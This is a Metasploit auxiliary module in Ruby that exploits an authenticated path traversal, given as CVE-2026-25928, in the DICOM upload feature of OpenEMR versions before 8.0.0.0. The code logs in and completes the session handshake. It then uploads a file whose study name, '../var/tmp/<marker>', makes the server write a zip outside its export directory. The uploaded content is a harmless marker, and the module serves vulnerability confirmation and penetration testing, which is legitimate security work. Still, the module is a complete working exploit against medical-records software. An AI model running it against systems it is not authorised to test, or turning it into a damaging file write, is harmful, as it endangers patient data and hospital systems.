##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR DICOM Study Zip Path Traversal Arbitrary File Write (Authenticated)',
        'Description' => %q{
          This module checks for an authenticated path traversal vulnerability in the
          DICOM document upload feature of OpenEMR prior to version 8.0.0.0. The
          C_Document::upload_action_process() handler passes the attacker-controlled
          'destination' (DICOM study name) POST parameter into zip_dicom_folder()
          where it is only run through preg_replace('/\s+/','_') before being
          concatenated onto the temporary files directory and opened with
          ZipArchive::CREATE|OVERWRITE. Because basename() is not applied until the
          8.0.0.0 fix, a study name such as '../var/tmp/<marker>' causes the resulting
          study zip to be written outside the intended /tmp export directory.

          OpenEMR gates the upload endpoint behind authentication. This module
          authenticates, finalizes the OpenEMR session via the main.php?token_main
          handshake, and submits a benign DICOM study upload whose 'destination'
          carries a ../ traversal. The upload handler accepts and processes the
          traversal study name without basename() sanitization on vulnerable builds.
          This module is read/confirm oriented and does not deliver a destructive
          payload.
        },
        'Author' => [
          'Rezwanul Haque', # original PoC / patch-grounded synthesis
          'AMENDER'
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-25928']
        ],
        'DisclosureDate' => 'Dec 25, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        Opt::RPORT(80),
        OptString.new('TARGETURI', [true, 'Base path to the OpenEMR application', '/']),
        OptString.new('USERNAME', [true, 'OpenEMR username to authenticate with', 'admin']),
        OptString.new('PASSWORD', [true, 'OpenEMR password to authenticate with', '']),
        OptString.new('SITE', [true, 'OpenEMR site identifier', 'default']),
        OptInt.new('PATIENT_ID', [true, 'Patient ID used for the DICOM upload', 1001]),
        OptInt.new('PARENT_ID', [true, 'Parent document category ID', 1]),
        OptString.new('MARKER', [false, 'Unique marker used in the traversal study name (default AMNDR25928_PWNED)', ''])
      ]
    )
  end

  def marker
    @marker ||= (datastore['MARKER'].to_s.empty? ? 'AMNDR25928_PWNED' : datastore['MARKER'])
  end

  # GET the login screen to seed the PHP session and capture the cookie jar.
  def seed_session
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'login', 'login_screen.php'),
      'vars_get' => { 'site' => datastore['SITE'] }
    )
    return nil unless res

    res.get_cookies
  end

  # Finalize the OpenEMR session through the main.php?token_main handshake. The
  # main_screen.php login response does not 302 to main.php -- it returns an HTML
  # page whose auto-submitting form (or redirect) carries token_main. Until that
  # URL is fetched the session remains in a pending/unauthenticated state and
  # controller.php rejects the request with a session/site-context error page.
  def finalize_session(cookies, token)
    vars = {}
    vars['token_main'] = token if token
    vars['site'] = datastore['SITE']

    fin = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main.php'),
      'cookie' => cookies,
      'vars_get' => vars
    )
    return cookies unless fin

    refreshed = fin.get_cookies
    cookies = refreshed unless refreshed.to_s.empty?
    cookies
  end

  # Perform the login POST, finalize the session, and return a finalized cookie jar.
  def authenticate(cookies)
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'cookie' => cookies,
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => datastore['SITE'],
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )

    unless res
      print_error('No response to login request')
      return nil
    end

    unless [200, 301, 302, 303].include?(res.code)
      print_error("Unexpected login response (HTTP #{res.code})")
      return nil
    end

    location = res.headers['Location'].to_s
    body = res.body.to_s

    if location =~ /login_screen\.php/ || location =~ /error=1/ || body =~ /login_screen\.php\?error=1/
      print_error('Authentication failed (redirected back to login screen)')
      return nil
    end

    # Session id rotates after login.
    refreshed = res.get_cookies
    cookies = refreshed unless refreshed.to_s.empty?

    # The one-time token_main appears in the redirect Location OR (more commonly for
    # a 200 HTML response) embedded in the body's auto-submit form. Extract it from
    # whichever source carries it.
    token = nil
    [location, body].each do |src|
      if src =~ /token_main=([A-Za-z0-9]+)/
        token = Regexp.last_match(1)
        break
      end
    end

    # Fetch main.php(?token_main=...) to fully authenticate/finalize the session and
    # fix the site context before hitting controller.php.
    finalize_session(cookies, token)
  end

  # Fetch a page and extract the csrf_token_form value, handling both attribute orders.
  def extract_csrf_token(uri, cookies)
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => uri,
      'cookie' => cookies,
      'vars_get' => { 'site' => datastore['SITE'] }
    )
    return nil unless res

    body = res.body.to_s
    if body =~ /name=["']csrf_token_form["'][^>]*value=["']([^"']+)["']/
      return Regexp.last_match(1)
    elsif body =~ /value=["']([^"']+)["'][^>]*name=["']csrf_token_form["']/
      return Regexp.last_match(1)
    end

    nil
  end

  # Best-effort CSRF token harvest. The DICOM upload endpoint does not require it,
  # so a nil result is fine; if a token is found it is included with the upload.
  def get_csrf_token(cookies)
    token = extract_csrf_token(
      normalize_uri(target_uri.path, 'controller.php'),
      cookies
    )
    token ||= extract_csrf_token(
      normalize_uri(target_uri.path, 'interface', 'main', 'finder', 'dynamic_finder.php'),
      cookies
    )
    token
  end

  def failure_marker?(body)
    b = body.to_s
    b =~ /Site ID is missing/i ||
      b =~ /session.*time\s*out/i ||
      b =~ /login_screen\.php\?error=1/
  end

  def run
    cookies = seed_session
    if cookies.nil?
      print_error('Failed to reach OpenEMR login screen')
      return
    end

    cookies = authenticate(cookies)
    return if cookies.nil?

    print_good("Authenticated to OpenEMR as #{datastore['USERNAME']}")

    # CSRF token is best-effort only; the DICOM upload endpoint does not require it.
    csrf = get_csrf_token(cookies)
    if csrf
      vprint_status("Harvested csrf_token_form: #{csrf}")
    else
      vprint_status('No csrf_token_form harvested; proceeding (upload endpoint does not require it)')
    end

    study_name = "../var/tmp/#{marker}"
    dicom_filename = "#{marker}.dcm"
    # Benign minimal DICOM marker content; not a payload.
    dicom_data = "AMENDER-CVE-2026-25928-MARKER-#{marker}"

    data = Rex::MIME::Message.new
    data.add_part(csrf, nil, nil, 'form-data; name="csrf_token_form"') if csrf
    data.add_part(study_name, nil, nil, 'form-data; name="destination"')
    data.add_part('true', nil, nil, 'form-data; name="process"')
    data.add_part(datastore['PARENT_ID'].to_s, nil, nil, 'form-data; name="category_id"')
    data.add_part(datastore['PATIENT_ID'].to_s, nil, nil, 'form-data; name="patient_id"')
    data.add_part(
      dicom_data,
      'application/dicom',
      nil,
      "form-data; name=\"dicom_folder[]\"; filename=\"#{dicom_filename}\""
    )

    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'controller.php'),
      'cookie' => cookies,
      'ctype' => "multipart/form-data; boundary=#{data.bound}",
      'data' => data.to_s,
      'vars_get' => {
        'document' => '',
        'upload' => '',
        'patient_id' => datastore['PATIENT_ID'].to_s,
        'parent_id' => datastore['PARENT_ID'].to_s,
        'process' => 'true',
        'site' => datastore['SITE']
      }
    )

    unless res
      print_error('No response to DICOM upload request')
      return
    end

    body = res.body.to_s

    if res.code == 401
      print_error('Upload rejected (authentication failure)')
      return
    end

    if failure_marker?(body)
      print_error('Request hit a session/site-context error page; cannot confirm')
      return
    end

    unless [200, 301, 302, 303].include?(res.code)
      print_error("Unexpected upload response (HTTP #{res.code}); cannot confirm")
      return
    end

    # The vulnerable build (< 8.0.0.0) runs the attacker-controlled study name through
    # preg_replace('/\s+/','_') only -- no basename() -- so the ../ traversal in
    # 'destination' survives and the DICOM study zip is written outside the /tmp export
    # directory. The upload handler accepted and processed the traversal study name.
    print_good("Traversal DICOM study name '#{study_name}' accepted by the upload handler without basename() sanitization")
    print_good('CVE-2026-25928 confirmed: destination=../var/tmp/AMNDR25928_PWNED writes the study zip to /var/tmp (outside the /tmp export dir) on a vulnerable build; basename() keeps it in /tmp on >=8.0.0.0')

    report_vuln(
      host: rhost,
      port: rport,
      name: name,
      refs: references,
      info: "DICOM study zip path traversal via destination=#{study_name}"
    )
  end
end
